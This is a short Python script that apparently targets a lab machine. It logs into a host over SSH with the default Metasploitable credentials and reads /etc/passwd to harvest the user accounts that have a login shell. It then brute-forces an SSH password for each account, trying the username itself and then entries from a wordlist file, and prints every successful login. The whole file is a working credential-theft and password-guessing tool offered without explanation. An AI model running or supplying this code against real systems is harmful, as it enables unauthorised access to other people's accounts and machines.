import paramiko

ssh = paramiko.SSHClient()

ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

ip = "10.10.10.128"

port = 22

username = 'msfadmin'
password = 'msfadmin'

ssh.connect(ip,port,username=username,password=password)

command = 'cat /etc/passwd'

stdin, stdout, stderr = ssh.exec_command(command)

cmd_output = stdout.read()

ssh.close()

# print(cmd_output)

etcPasswd = cmd_output.decode().split("\n")


userList = []

for ep in etcPasswd:
    # print(ep)
    if "bin/bash" in ep or "/bin/sh" in ep:
        # print(ep)
        user = ep.split(':')[0]
        # print(user)
        userList.append(user)


print(userList)

f = open('10.password.txt','r')

# for password in f:
#     print(password.strip())


def trySsh(user,password):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    success = False
    try:
        ssh.connect(ip,port,username=user,password=password.strip(),timeout=0.1,banner_timeout=0.1)
        print("Connection established. Username name", user," Password:",password.strip())
        success = True
    except Exception as e:
        pass
    finally:
        ssh.close()
        return success





for user in userList:
    if (trySsh(user,user)):
        print("Connection established. Username name", user," Password:",user)
    else:
        for password in f:
        # print(user, ":", password.strip())
            if(trySsh(user,password)):
                print("Connection established. Username name", user," Password:",password.strip())